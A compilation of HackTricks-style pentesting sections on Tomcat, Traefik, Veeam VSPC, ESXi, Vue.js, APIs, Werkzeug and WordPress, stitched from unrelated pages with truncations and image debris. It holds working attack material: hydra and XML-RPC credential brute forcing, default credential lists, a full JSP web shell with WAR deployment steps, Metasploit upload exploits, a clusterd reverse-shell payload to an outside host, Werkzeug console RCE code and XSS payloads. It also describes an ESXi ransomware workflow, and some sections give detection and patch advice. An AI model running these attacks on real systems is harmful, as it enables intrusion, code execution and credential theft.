- A standalone/default-style installation often listens on **port 8080**, but production connectors can use any port or sit behind a reverse proxy. - **Common Tomcat error:** <figure><img src="../../../images/image (150).png" alt=""><figcaption></figcaption></figure>

> Source: HackTricks

---

## **Brute-force attack**

To attempt a brute force attack on the manager directory, one can use:

```bash
hydra -L users.txt -P /usr/share/seclists/Passwords/darkweb2017-top1000.txt -f 10.10.10.64 http-get /manager/html
```

Along with setting various parameters in Metasploit to target a specific host.

> Source: HackTricks

---

## **Default Credentials**

The **`/manager/html`** directory is particularly sensitive as it allows the upload and deployment of WAR files, which can lead to code execution. This directory is protected by basic HTTP authentication, with common credentials being: - admin:admin - tomcat:tomcat - admin: - admin:s3cr3t - tomcat:s3cr3t - admin:tomcat These credentials can be tested using:

```bash
msf> use auxiliary/scanner/http/tomcat_mgr_login
```

Another notable directory is **`/manager/status`**, which displays the Tomcat and OS version, aiding in vulnerability identification.

> Source: HackTricks

---

## **Manager application location**

Probe for the standard **`/manager`** and **`/host-manager`** applications, while allowing for nonstandard context paths or removal. Modern default configurations do not grant remote management access merely because the application exists.

> Source: HackTricks

---

## **Username Enumeration**

For Tomcat versions older than 6, it's possible to enumerate usernames through:

```bash
msf> use auxiliary/scanner/http/tomcat_enum
```

> Source: HackTricks

---

## **Version identification**

To find the version of Apache Tomcat, a simple command can be executed:

```bash
curl -s http://tomcat-site.local:8080/docs/ | grep Tomcat
```

This will search for the term "Tomcat" in the documentation index page, revealing the version in the title tag of the HTML response.

> Source: HackTricks

---

## Post-exploitation

The file-based realm commonly uses `tomcat-users.xml` to define Tomcat users and their roles. Other Realm implementations can store identities elsewhere.

```bash
find / -name tomcat-users.xml 2>/dev/null
```

Example:

```xml
[...] [...] <role rolename="manager-gui" /> <user username="tomcat" password="tomcat" roles="manager-gui" /> <role rolename="admin-gui" /> <user username="admin" password="admin" roles="manager-gui,admin-gui" />
```

> Source: HackTricks

---

## RCE

Finally, if you have access to the Tomcat Web Application Manager, you can **upload and deploy a .war file (execute code)**.

> Source: HackTricks

---

## Limitations

WAR deployment requires the appropriate Manager role: `manager-gui` for the HTML interface or `manager-script` for the text API used by `curl`. `manager-status` is read-only, while `admin-gui` and `admin-script` belong to the separate Host Manager application. Realm users and roles may be defined in `tomcat-users.xml`, whose path varies by installation (for example, `/usr/share/tomcat9/etc/tomcat-users.xml`). See [Post-exploitation](#post-exploitation).

```bash
# tomcat6-admin (debian) or tomcat6-admin-webapps (rhel) has to be installed # deploy under "path" context path curl --upload-file monshell.war -u 'tomcat:password' "http://localhost:8080/manager/text/deploy?path=/monshell" # undeploy curl "http://tomcat:Password@localhost:8080/manager/text/undeploy?path=/monshell"
```

> Source: HackTricks

---

## Manual method - Web shell

Create **index.jsp** with this [content](https://raw.githubusercontent.com/tennc/webshell/master/fuzzdb-webshell/jsp/cmd.jsp):

```java
<FORM METHOD=GET ACTION='index.jsp'> <INPUT name='cmd' type=text> <INPUT type=submit value='Run'> </FORM> <%@ page import="java.io.*" %> <% String cmd = request.getParameter("cmd"); String output = ""; if(cmd != null) { String s = null; try { Process p = Runtime.getRuntime().exec(cmd,null,null); BufferedReader sI = new BufferedReader(new InputStreamReader(p.getInputStream())); while((s = sI.readLine()) != null) { output += s+""; } } catch(IOException e) { e.printStackTrace(); } } %> <pre><%=output %></pre>
```

```bash
mkdir webshell cp index.jsp webshell cd webshell jar -cvf ../webshell.war * webshell.war is created # Upload it
```

You could also install this (allows upload, download and command execution): [http://vonloesch.de/filebrowser.html](http://vonloesch.de/filebrowser.html)

> Source: HackTricks

---

## Metasploit

```bash
use exploit/multi/http/tomcat_mgr_upload msf exploit(multi/http/tomcat_mgr_upload) > set rhost <IP> msf exploit(multi/http/tomcat_mgr_upload) > set rport <port> msf exploit(multi/http/tomcat_mgr_upload) > set httpusername <username> msf exploit(multi/http/tomcat_mgr_upload) > set httppassword <password> msf exploit(multi/http/tomcat_mgr_upload) > exploit
```

> Source: HackTricks

---

## Using [Clusterd](https://github.com/hatRiot/clusterd)

```bash
clusterd.py -i 192.168.1.105 -a tomcat -v 5.5 --gen-payload 192.168.1.6:4444 --deploy shell.war --invoke --rand-payload -o windows
```

> Source: HackTricks

---

## Differential validation

Test only an authorized environment and begin with one request per protocol. The backend used for validation **must consume the complete request body before responding** and log when its accepted connection is released; otherwise Traefik may release the upstream immediately and hide whether a resource was retained. Client-side waiting by itself proves only that the client has not received a response. For a short lab run, enable HTTP/3 and reduce the incoming read timeout on the same HTTPS entrypoint:

```yaml
entryPoints: websecure: address: ":8443" http3: advertisedPort: 8443 transport: respondingTimeouts: readTimeout: 5s
```

Then send identical uploads over HTTP/1.1 and HTTP/3. Ensure that the total body duration exceeds the configured timeout; a curl build with HTTP/3 support is required for `--http3-only`.

```bash
URL='https://localhost:8443/' slow_body() { for _ in $(seq 1 8); do printf x; sleep 4; done; } slow_body | curl -vk -T - --http1.1 "$URL" slow_body | curl -vk -T - --http3-only "$URL"
```

Interpret the test using both proxy output and backend connection-lifetime logs: | Observation | Meaning | | --- | --- | | HTTP/1.1 releases the upstream near 5 seconds, but HTTP/3 …

> Source: HackTricks

---

## HTTP/3 slow-body resource exhaustion

Traefik normally applies `entryPoints.<name>.transport.respondingTimeouts.readTimeout` to the TCP connection used by HTTP/1.1 and HTTP/2. HTTP/3 uses QUIC instead: in the affected implementation, Traefik copied the HTTPS `Handler` into a separate quic-go `http3.Server` but did not carry over an equivalent request-read deadline. The timeout could therefore appear in parsed configuration and DEBUG output while remaining ineffective for HTTP/3. An attacker can start a valid HTTP/3 upload and then send body bytes very slowly, or stop sending without closing the stream. If the reverse proxy has already opened a connection to an application that reads the complete body before responding, every incomplete request can pin one upstream connection. Many low-bandwidth requests can consequently exhaust a bounded backend connection pool without requiring a traffic-volume flood. This protocol-differential bug affected Traefik `v2.8.2` through `v2.11.55` and `v3.0.0` through `v3.7.11`; the maintained fixes are `v2.11.56` and `v3.7.12`.

> Source: HackTricks

---

## Operational signals and remediation

Slow bodies are syntactically valid and transfer little data, so byte-rate or request-rate alerts alone may miss them. Correlate protocol (`h3`), unusually long request-body duration, active upstream connections, pool wait time, and requests terminated with deadline errors. A growing backend pool with long-lived HTTP/3 uploads is more useful evidence than a client that simply remains connected. Upgrade affected installations to Traefik `v2.11.56`, `v3.7.12`, or a later maintained release. Unsupported affected branches require migration rather than waiting for a branch-specific patch.

> Source: HackTricks

---

## White-box review checklist

Treat timeout configuration as a claim to verify, not proof of enforcement. Review each protocol-specific server construction and follow the value to the primitive that interrupts body reads: - A `SetReadDeadline` call on a TCP socket cannot constrain a QUIC stream. - Reusing an `http.Handler` does not automatically inherit the source `http.Server` timeouts, limits, or cancellation behavior. - A deadline implementation must interrupt a `Read` that is **already blocked** waiting for the next body byte. Merely checking elapsed time after `Read` returns remains bypassable when the peer stops transmitting. - With a custom quic-go body wrapper, expiry must close or cancel the HTTP/3 body/stream; closing quic-go's HTTP/3 body cancels the stream read and unblocks the handler. The Traefik fix wraps the HTTP/3 handler and uses `http.NewResponseController(rw).SetReadDeadline(...)` for requests that may carry a body. It also propagates `IdleTimeout` and `MaxHeaderBytes` to `http3.Server`, providing a useful review pattern for protocol-parity regressions.

> Source: HackTricks

---

## Global-session identity confusion

The VSPC agent certificate encodes identifiers rather than a conventional username:

```text
CN = <agentId GUID> O = "<companyId GUID>[;<clusteredAgentId GUID>]" OU = <locationId GUID>
```

In affected VSPC 9 builds, authorization asked whether the attacker-supplied `clusteredAgentId` existed in a process-global login dictionary. It did **not** verify that the matching login belonged to the certificate, TLS connection, or socket making the current request. A peer claiming an active agent's GUID could therefore inherit the authorization state of that other connection. This became exploitable because strong certificate authorization was disabled by default. A self-signed certificate that failed chain validation could still complete the enrollment path as a guest; the later GUID-only lookup then found the real agent's login. When that lookup passed, VSPC installed neither the anonymous nor the secondary-agent RPC interceptor, leaving unrestricted default method invocation. This is a useful review pattern for RMM, MDM, backup, and IoT control planes: test whether attacker-controlled device or tenant IDs are looked up in shared login state after a permissive enrollment handshake. An …

> Source: HackTricks

---

## Converting transient impersonation into a credential

Once the interceptor was skipped, `IServerCertificateDispatcher.IssueCertificateForAgent` returned a password-protected PKCS#12 bundle, its password, a private key, and an agent certificate signed by the console's agent root CA. Reconnecting with this genuine certificate removed the dependency on the victim agent remaining online and converted session confusion into a durable authenticated foothold. When auditing a similar agent protocol, enumerate certificate-issuance, key-rotation, bootstrap-token, and device-recovery RPCs immediately after any temporary authorization bypass. Also verify revocation: upgrading VSPC fixes issuance but does not automatically invalidate agent certificates issued before the upgrade.

> Source: HackTricks

---

## Finding a connected agent identifier

The GUID is not realistically brute-forceable, but it is not a credential. The demonstrated collection opportunities were: - **TLS 1.2 capture:** the client `Certificate` message precedes `ChangeCipherSpec`, exposing the certificate subject and its GUIDs to an on-path observer. - **Managed Windows endpoint:** ordinary `BUILTIN\Users` members could read `HKLM\SOFTWARE\Veeam\VAC\Agent\AgentId`, agent logs, or the installed agent certificate. - **Existing console/API access:** an operator or compromised portal session can obtain the enrolled agent identifiers. A valid candidate must normally correspond to an agent that is connected at that moment, because only a successful certificate-validating login populates the vulnerable global login table.

> Source: HackTricks

---

## Log-based detection

VSPC logs live below `%ProgramData%\Veeam\Veeam Availability Console\Log\`. On patched servers, an attempt to call the deleted file-write method produces the deliberately useful misspelled token below; search `Suspicio` to cover both spellings and anchor the event on `ServerEndpointDownloadAcceptor`.

```text
Suspicios call from channel Id: <channel-guid> Path '<path>' is outside of the allowed service folders. Suspicious call from channel Id: <channel-guid>
```

The first line is the high-confidence deleted-`SaveFiles` guard. The second can also arise when a remaining write method targets a path outside its allowlist. Deduplicate error events because they may also be copied into `Server_error.log`, and correlate the channel GUID with `Incoming method call 'SaveFiles'` in `Agent_Communication.log`. Unpatched builds have no path guard, but `FromVmbpDownloader` logs the full destination. Alert when `Saving file <full path>` points outside expected VSPC shares, especially to `C:\inetpub\wwwroot`, a service-binary directory, or another executable/configuration location. For agent impersonation, correlate the same agent GUID and replacement channel across `AgentAuthorization.log` and …

> Source: HackTricks

---

## Patch and containment

Veeam states that VSPC **9.2.1.33875 and all earlier version 9 builds** are affected and that the fixed release is **9.3.0.35057**. Remediation requires upgrading rather than installing a 9.2.x hotfix. Restrict TCP/9999 to management-agent networks and assess every exposed Cloud Connect path on TCP/6180. If the logs indicate certificate issuance to an impersonated agent, do not treat the software upgrade as credential revocation: temporarily rejecting the affected agent reduces a stolen certificate to the anonymous RPC surface, but certificate-remediation guidance should be obtained from Veeam Support.

> Source: HackTricks

---

## Safe patch-state fingerprinting

Bishop Fox's [CVE-2026-58073-check](https://github.com/BishopFox/CVE-2026-58073-check) scanner fingerprints a pre-authentication protocol change without presenting a certificate, registering a receiver, requesting credentials, or writing a file. It first advertises protocol version 6 and requires VSPC's receiver-not-found response; only after this product gate succeeds does it advertise version 7. | Result | Version 6 | Version 7 | | --- | --- | --- | | Missing KB4893 fixes | `Requested receiver not found` | socket closes with zero response bytes | | KB4893 fixes present | `Requested receiver not found` | parsed receiver-not-found XML response | | Not VSPC / filtered | fingerprint gate fails | no vulnerable verdict | This two-stage design prevents an unrelated quiet service or firewall from being classified as vulnerable merely because the version-7 probe returned no data. ```bash git clone https://github.com/BishopFox/CVE-2026-58073-check cd CVE-2026-58073-check # Direct ConnectionHub; TCP/9999 is the default python3 cve_2026_58073_check.py vspc.example.com --brief # Cloud Connect relay transport is auto-detected on TCP/6180 python3 cve_2026_58073_check.py cc-gw.example.com:6180 …
```

> Source: HackTricks

---

## Bruteforce

```bash
msf> auxiliary/scanner/vmware/vmware_http_login
```

If you find valid credentials, you can use more metasploit scanner modules to obtain information.

> Source: HackTricks

---

## Attack Workflow inside Virtual Estates

* **Develop**: maintain a lightweight management agent (e.g., *MrAgent*), encryptor (e.g., *Mario*), and leak infrastructure. * **Infiltrate**: compromise vSphere management, enumerate hosts, steal data, and stage payloads. * **Deploy**: push agents to each ESXi host, let them poll C2, and pull the encryptor when instructed. * **Extort**: leak proof-of-compromise data and run ransom chats once encryption is confirmed.

> Source: HackTricks

---

## Hypervisor Takeover Primitives

Once command execution on an ESXi console/SSH session is obtained, attackers typically run the following management commands to fingerprint and isolate the host before ransomware deployment:

```bash
uname -a # hostname / build metadata for tracking esxcli --formatter=csv network nic list # adapter + MAC inventory esxcli --formatter=csv network ip interface ipv4 get esxcli network firewall set --enabled false /etc/init.d/vpxa stop # cut vCenter off from the host passwd root # rotate credentials under attacker control
```

The same agent usually keeps a persistent loop that polls a hard-coded C2 URI. Any unreachable status triggers retries, meaning the beacon stays live until operators push instructions.

> Source: HackTricks

---

## Layered Encryption Upgrades

Recent Mario builds replace the original linear, single-key routine with a sparse, multi-key design optimised for multi-hundred-gigabyte VMDKs: * **Key schedule**: Generate a 32-byte primary key (stored around `var_1150`) and an independent 8-byte secondary key (`var_20`). Data is first transformed with the primary context and then re-mixed with the secondary key before disk writes. * **Per-file headers**: Metadata buffers (e.g. `var_40`) track chunk maps and flags so the attackers' private decryptor can reconstruct the sparse layout. * **Dynamic chunking**: Instead of a constant `0xA00000` loop, chunk size and offsets are recomputed based on file size, with thresholds extended up to ~8 GB to match modern VM images. * **Sparse coverage**: Only strategically chosen regions are touched, dramatically reducing runtime while still corrupting VMFS metadata, NTFS/EXT4 structures inside the guest or backup indexes. * **Instrumentation**: Upgraded builds log per-chunk byte counts and totals (encrypted/skipped/failed) to stdout, giving affiliates telemetry during live intrusions without extra tooling.

> Source: HackTricks

---

## VMware ESX / vCenter Pentesting — Enumeration

```bash
nmap -sV --script "http-vmware-path-vuln or vmware-version" -p <PORT> <IP> msf> use auxiliary/scanner/vmware/esx_fingerprint msf> use auxiliary/scanner/http/ms15_034_http_sys_memory_dump
```

> Source: HackTricks

---

## CSRF in Axios / fetch

SPAs still need deliberate CSRF defenses. `SameSite=Lax` or `Strict` blocks cookies on many cross-site requests, but coverage depends on method, navigation context, browser behavior, and whether sibling subdomains are attacker-controlled.

```js
axios.post('/api/transfer', data, { headers: { 'X-CSRF-TOKEN': token } })
```

> Source: HackTricks

---

## Click-jacking

Prevent framing with CSP `frame-ancestors`; `X-Frame-Options` is a useful legacy fallback. Sending both is defense in depth, not a requirement for standards-compliant modern browsers.

```http
X-Frame-Options: DENY Content-Security-Policy: frame-ancestors 'none';
```

> Source: HackTricks

---

## Content-Security-Policy pitfalls

Runtime template compilation can conflict with a strict CSP. Prefer a runtime-only build with precompiled templates so the application does not need eval-like compilation; confirm the exact Vue version and build rather than adding `'unsafe-eval'` blindly.

```http
Content-Security-Policy: default-src 'self'; script-src 'self';
```

> Source: HackTricks

---

## Open redirects with vue-router

Applications sometimes use an unchecked `next` value with `window.location` or an external-navigation helper, creating an open redirect. The earlier page specifically named `router.push`, `<router-link>`, and a `javascript:` destination. Preserve those as test inputs for application wrappers and dynamic URL props, but Vue Router navigation is normally route-oriented, so do not assume the bare router accepts every external scheme without validating the deployed version and normalization path.

```js
window.location.assign(this.$route.query.next) // DANGER: validate origin/scheme
```

Prefer a server-side mapping from a short identifier to an approved destination; if a URL must be accepted, apply an allowlist rather than a denylist.

> Source: HackTricks

---

## Prototype pollution and HTML-context confusion in `vue-i18n`

`vue-i18n`'s flat-JSON resolver has accepted `__proto__` paths that write to `Object.prototype`. Trace whether an attacker can supply locale objects or remote translation bundles, then look for polluted properties reaching a secondary gadget rather than treating the write alone as code execution.

```js
handleFlatJson({ '__proto__.polluted': 'yes' }) console.log(({}).polluted) // "yes" on affected versions
```

Do not treat `escapeParameterHtml: true` as a sanitizer for the **final translation string**. Affected `vue-i18n` releases escaped interpolated parameters as text but could still produce executable markup when a translation placed the parameter in an HTML attribute and the result was passed to `v-html`. This is particularly relevant for remotely managed translations and low-privileged locale editors.

```html

```

Audit every `$t()`/`t()` flow into `v-html` and sanitize the complete rendered HTML under an explicit policy. The reviewed advisory identifies 9.14.5, 10.0.8 and 11.1.10 as the first patched release in each maintained branch.

> Source: HackTricks

---

## Supply-chain attacks (node-ipc – March 2022)

The sabotage of **node-ipc**—pulled by Vue CLI—showed how a transitive dependency can run arbitrary code on dev machines. Pin versions and audit often.

```shell
npm ci --ignore-scripts # safer install
```

> Source: HackTricks

---

## Dynamic attribute / event names

User-supplied names in `v-bind:[attr]` or `v-on:[event]` expand the attack surface and can bypass application allowlists. Vue applies its own attribute/event handling and CSP still applies, so validate behavior against the deployed Vue version rather than assuming every `on*` name becomes a native handler.

```html
<img v-bind:[userAttr]="payload">
```

> Source: HackTricks

---

## Dynamic component (`<component :is>`)

Allowing an untrusted component identifier in `:is` may expose components that were not intended for the user. A string containing `<script>` is not automatically compiled as an inline template; server compromise requires a separate path that treats attacker input as template source.

```html
<component :is="userChoice"></component>
```

> Source: HackTricks

---

## Filters / render functions that eval

Legacy filters that build render strings or call `eval`/`new Function` on user data are another XSS vector—replace them with computed properties.

```js
Vue.filter('run', code => eval(code)) // DANGER
```

> Source: HackTricks

---

## SSR attribute-name splitting in object `v-bind`

When auditing SSR, test the **keys** of objects spread with `v-bind="attrs"`, not only their values. `@vue/server-renderer` through 3.5.41 checked dynamic attribute names against a blacklist that omitted carriage return (`U+000D`). A raw CR in an attacker-controlled key therefore reached the HTML response; the browser normalised it to LF and split one intended name into several attributes. This can create a zero-interaction XSS when an object from a CMS, form builder, API or stored JSON is spread onto an element. The published advisory listed no patched version at publication time.

```js
// Reaches <input v-bind="attrs"> during SSR const attrs = { ['x\rautofocus\ronfocus']: 'alert(document.domain)' } // Browser parses: x="" autofocus="" onfocus="alert(document.domain)"
```

This is an **SSR-only** parser differential: client-side Vue uses `setAttribute()`, which rejects such a name. Send the key through the real input path (for example, JSON `"x\rautofocus\ronfocus"`), inspect the raw response bytes before hydration, and verify whether intermediaries preserve the CR. A source-code review should trace both property names and values into `v-bind="object"` or equivalent …

> Source: HackTricks

---

## Untrusted templates in SSR

During server-side rendering, the template runs **on your server**; injecting user HTML can escalate XSS to full Remote Code Execution (RCE). CVEs in `vue-template-compiler` prove the risk.

```js
// DANGER – never do this const app = createSSRApp({ template: userProvidedHtml })
```

Vue CSTI payloads and version-specific compiler gadgets are documented in [Client Side Template Injection](../../pentesting-web/client-side-template-injection-csti.md); keep this page focused on Vue-specific sinks and SSR boundaries.

> Source: HackTricks

---

## v-bind with src or href

Binding a user string to URL-bearing attributes (`href`, `src`, `xlink:href`, `formaction` …) lets payloads such as `javascript:alert(1)` run when the link is followed.

```html
<a v-bind:href="userInput">Click me</a> <script> new Vue({ el: '#app', data: { userInput: 'javascript:alert(1)' } }) </script>
```

> Source: HackTricks

---

## v-html Directive

The `v-html` directive renders **raw** HTML. `<script>` elements inserted through the underlying `innerHTML` operation are normally inert, but active attributes and elements such as an image `onerror` can still produce XSS. Never pass unsanitized user input to `v-html`.

```html
<script> new Vue({ el: '#app', data: { htmlContent: '<img src=x onerror=alert(1)>' } }) </script>
```

> Source: HackTricks

---

## v-on with user-controlled handlers

If an attacker controls a Vue **template**, directive expressions such as `v-on:click="..."` become code in the compiled render function. Merely storing the string `alert(1)` in a data property does not execute it as JavaScript; the dangerous condition is untrusted template source.

```html
<button v-on:click="alert(document.domain)">Click me</button> <script> new Vue({ el: '#app', data: {} }) </script>
```

> Source: HackTricks

---

## API Pentesting Methodology Summary

Pentesting APIs involves a structured approach to uncovering vulnerabilities. This guide encapsulates a comprehensive methodology, emphasizing practical techniques and tools.

> Source: HackTricks

---

## **Effective Tricks for API Pentesting**

- **SOAP/XML Vulnerabilities**: Explore XXE vulnerabilities, although DTD declarations are often restricted. CDATA tags may allow payload insertion if the XML remains valid. - **Privilege Escalation**: Test endpoints with varying privilege levels to identify unauthorized access possibilities. - **CORS Misconfigurations**: Check whether untrusted origins can make credentialed requests **and read the response**. CORS and CSRF are related browser trust boundaries but are not interchangeable: CSRF can trigger a state change without response access, while exploitable CORS can expose response data to attacker-controlled JavaScript. - **Endpoint Discovery**: Leverage API patterns to discover hidden endpoints. Tools like fuzzers can automate this process. - **Parameter Tampering**: Experiment with adding or replacing parameters in requests to access unauthorized data or functionalities. - **HTTP Method Testing**: Vary request methods (GET, POST, PUT, DELETE, PATCH) to uncover unexpected behaviors or information disclosures. - **Content-Type Manipulation**: Switch between different content types (x-www-form-urlencoded, application/xml, application/json) to test for parsing issues or …

> Source: HackTricks

---

## **Practice Labs**

- [**VAmPI**](https://github.com/erev0s/VAmPI): A deliberately vulnerable API for hands-on practice, covering the OWASP top 10 API vulnerabilities. - [**DNE Online Calculator**](http://www.dneonline.com/calculator.asmx): A public SOAP calculator whose `?WSDL` document is useful for practicing WSDL import and baseline request generation. It is a third-party demonstration service, not an intentionally vulnerable target, so keep testing to its documented operations.

> Source: HackTricks

---

## **Tools and Resources for API Pentesting**

- **Kiterunner** discovers API routes and parameters using compiled route wordlists:

```bash
kr scan https://domain.com/api/ -w routes-large.kite -x 20 kr scan https://domain.com/api/ -A=apiroutes-220828 -x 20 kr brute https://domain.com/api/ -A=raft-large-words -x 20 -d=0 kr brute https://domain.com/api/ -w /tmp/lang-english.txt -x 20 -d=0
```

- **sj** audits exposed Swagger/OpenAPI definitions for weak authentication and generates command templates for manual testing. - **Postman** can import OpenAPI definitions from a file, URL, raw JSON/YAML, or a repository and generate a request collection, which is useful for preserving and replaying a discovered API surface. - Additional tools like **automatic-api-attack-tool**, **Astra**, and **restler-fuzzer** offer tailored functionalities for API security testing, ranging from attack simulation to fuzzing and vulnerability scanning. - **Cherrybomb** performs API-security checks from an OpenAPI Specification document.

> Source: HackTricks

---

## **Understanding API Types**

- **SOAP/XML Web Services**: WSDL describes services, operations, bindings, and endpoints and is often exposed through a `?wsdl` URL. Tools such as **SoapUI** and Burp's **Wsdler** extension can parse it and generate baseline requests. - **REST-style HTTP APIs**: JSON is common but not required. Look for an **OpenAPI** document (`openapi.json`, `swagger.json`, `/api-docs`) and render it with Swagger UI or import it into an HTTP client. WADL exists but is far less common in current deployments. - **GraphQL**: A query language for APIs offering a complete and understandable description of the data in your API.

> Source: HackTricks

---

## Console RCE

If Werkzeug's interactive debugger is exposed, `/console` may provide arbitrary Python execution. The debugger is intended only for development and must never be exposed in production.

```python
__import__('os').popen('whoami').read();
```

.png>) There are also public automation tools, such as [Werkzeug-Debug-RCE](https://github.com/its-arun/Werkzeug-Debug-RCE), and a Metasploit module.

> Source: HackTricks

---

## Pin Protected - Path Traversal

In some occasions the **`/console`** endpoint is going to be protected by a pin. If you have a **file traversal vulnerability**, you can leak all the necessary info to generate that pin.

> Source: HackTricks

---

## Werkzeug Console PIN Exploit

Force a debug error page in the app to see this:

```
The console is locked and needs to be unlocked by entering the PIN. You can find the PIN printed out on the standard output of your shell that runs the server
```

The console normally requires a project-specific PIN printed to the server's command line. When an authorized assessment also has arbitrary file read, the version-specific PIN algorithm and its inputs can be studied in Werkzeug's [`debug/__init__.py`](https://github.com/pallets/werkzeug/blob/master/src/werkzeug/debug/__init__.py). Obtain the source for the exact deployed version because the algorithm has changed over time. To exploit the console PIN, two sets of variables, `probably_public_bits` and `private_bits`, are needed:

> Source: HackTricks

---

## **`private_bits`**

- **`uuid.getnode()`**: Fetches the MAC address of the current machine, with `str(uuid.getnode())` translating it into a decimal format. - To **determine the server's MAC address**, one must identify the active network interface used by the app (e.g., `ens3`). In cases of uncertainty, **leak `/proc/net/arp`** to find the device ID, then **extract the MAC address** from **`/sys/class/net/<device id>/address`**. - Conversion of a hexadecimal MAC address to decimal can be performed as shown below: ```python # Example MAC address: 56:00:02:7a:23:ac >>> print(0x5600027a23ac) 94558041547692 ``` - **`get_machine_id()`**: Concatenates data from `/etc/machine-id` or `/proc/sys/kernel/random/boot_id` with the first line of `/proc/self/cgroup` post the last slash (`/`). Code for `get_machine_id()` ```python def get_machine_id() -> t.Optional[t.Union[str, bytes]]: global _machine_id if _machine_id is not None: return _machine_id def _generate() -> t.Optional[t.Union[str, bytes]]: linux = b"" # machine-id is stable across boots, boot_id is not. for filename in "/etc/machine-id", "/proc/sys/kernel/random/boot_id": try: with open(filename, "rb") as f: value = f.readline().strip() except OSError: …
```

> Source: HackTricks

---

## **`probably_public_bits`**

- **`username`**: Refers to the user who initiated the Flask session. - **`modname`**: Typically designated as `flask.app`. - **`getattr(app, '__name__', getattr(app.__class__, '__name__'))`**: Generally resolves to **Flask**. - **`getattr(mod, '__file__', None)`**: Represents the full path to `app.py` within the Flask directory (e.g., `/usr/local/lib/python3.5/dist-packages/flask/app.py`). If `app.py` is not applicable, **try `app.pyc`**.

> Source: HackTricks

---

## Werkzeug Unicode chars

As observed in [**this issue**](https://github.com/pallets/werkzeug/issues/2833), affected Werkzeug versions did not close a request containing certain Unicode header characters. As explained in [**this writeup**](https://mizu.re/post/twisty-python), this could produce a CL.0 request-smuggling condition. This is because, In Werkzeug it's possible to send some **Unicode** characters and it will make the server **break**. However, if the HTTP connection was created with the header **`Connection: keep-alive`**, the body of the request won’t be read and the connection will still be open, so the **body** of the request will be treated as the **next HTTP request**.

> Source: HackTricks

---

## **Panel RCE**

**Modifying a php from the theme used (admin credentials needed)** Appearance → Theme Editor → 404 Template (at the right) Change the content for a php shell: .png>) Request the modified template through a route that renders it or, when the web server permits direct PHP execution in theme directories, access it directly. In this example the path is [http://10.11.1.234/wp-content/themes/twentytwelve/404.php](http://10.11.1.234/wp-content/themes/twentytwelve/404.php).

> Source: HackTricks

---

## MSF

You can use:

```bash
use exploit/unix/webapp/wp_admin_shell_upload
```

to get a session.

> Source: HackTricks

---

## **Get WordPress version**

Check if you can find the files `/license.txt` or `/readme.html` Inside the **source code** of the page (example from [https://wordpress.org/support/article/pages/](https://wordpress.org/support/article/pages/)): - grep

```bash
curl https://victim.com/ | grep 'content="WordPress'
```

- `meta name` .png>) - CSS link files .png>) - JavaScript files .png>)

> Source: HackTricks

---

## Extract versions in general

```bash
curl -H 'Cache-Control: no-cache, no-store' -L -ik -s https://wordpress.org/support/article/pages/ | grep http | grep -E '\?ver=' | sed -E 's,href=|src=,THIIIIS,g' | awk -F "THIIIIS" '{print $2}' | cut -d "'" -f2
```

> Source: HackTricks

---

## Get Plugins

```bash
curl -H 'Cache-Control: no-cache, no-store' -L -ik -s https://wordpress.org/support/article/pages/ | grep -E 'wp-content/plugins/' | sed -E 's,href=|src=,THIIIIS,g' | awk -F "THIIIIS" '{print $2}' | cut -d "'" -f2
```

> Source: HackTricks

---

## Get Themes

```bash
curl -s -X GET https://wordpress.org/support/article/pages/ | grep -E 'wp-content/themes' | sed -E 's,href=|src=,THIIIIS,g' | awk -F "THIIIIS" '{print $2}' | cut -d "'" -f2
```

> Source: HackTricks

---

## /wp-json/oembed/1.0/proxy - SSRF

On versions/configurations where the oEmbed proxy route is exposed to the tested user, try `https://wordpress-site.example/wp-json/oembed/1.0/proxy?url=https://<collaborator-host>/`. Modern core routes the fetch through `wp_safe_remote_get()`, which validates the URL and redirects to reduce SSRF; authentication, nonce, allowlist, and network controls also affect reachability. This is the response when it doesn't work: .png>)

> Source: HackTricks

---

## Plugins and Themes

Passive inspection will not necessarily reveal every installed plugin or theme. To expand coverage, actively enumerate candidate names from appropriate wordlists with tools that respect the assessment's request-rate limits.

> Source: HackTricks

---

## Users

- **ID Brute:** You get valid users from a WordPress site by Brute Forcing users IDs:

```bash
curl -s -I -X GET http://blog.example.com/?author=1
```

If the response is **200** or **30X**, the ID is **valid**. If the response is **400**, the ID is **invalid**. - **wp-json:** You can also try to get information about the users by querying:

```bash
curl http://blog.example.com/wp-json/wp/v2/users
```

Another `/wp-json/` endpoint that can reveal some information about users is:

```bash
curl http://blog.example.com/wp-json/oembed/1.0/embed?url=POST-URL
```

Note that this endpoint only exposes users that have made a post. **Only information about the users that has this feature enable will be provided**. Also note that **/wp-json/wp/v2/pages** could leak IP addresses. - **Login username enumeration**: When login in **`/wp-login.php`** the **message** is **different** is the indicated **username exists or not**.

> Source: HackTricks

---

## XML-RPC

If `xmlrpc.php` is enabled, its methods may expose password-guessing and pingback abuse surfaces. For example, [wpxploit](https://github.com/relarizky/wpxploit) automates several XML-RPC checks. Apply strict rate limits and test only with authorization. To see whether it is active, request **`/xmlrpc.php`** and send this method call: **Check**

```html
<methodCall> <methodName>system.listMethods</methodName> <params></params> </methodCall>
```

**Credential brute force** **`wp.getUserBlogs`**, **`wp.getCategories`** or **`metaWeblog.getUsersBlogs`** are some of the methods that can be used to brute-force credentials. If you can find any of them you can send something like:

```html
<methodCall> <methodName>wp.getUsersBlogs</methodName> <params> <param><value>admin</value></param> <param><value>pass</value></param> </params> </methodCall>
```

The message _"Incorrect username or password"_ inside a 200 code response should appear if the credentials aren't valid. (2) (2) (2) (2) (2) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (2) (4) (1).png>) .png>) With valid credentials and …

> Source: HackTricks

---

## `wp-cron.php` load testing

This file normally exists at the WordPress root as **`/wp-cron.php`**. WordPress checks due scheduled events during page requests and may spawn a non-blocking request to this endpoint. The work performed depends on the scheduled hooks; repeated requests are not inherently a heavy database query, but expensive or poorly locked jobs can create avoidable load. Test this only in a controlled environment because load testing can affect availability. For busy or latency-sensitive sites, administrators can set `DISABLE_WP_CRON` and invoke due events from a system scheduler at a controlled interval.

> Source: HackTricks

---

## Automatic Tools

```bash
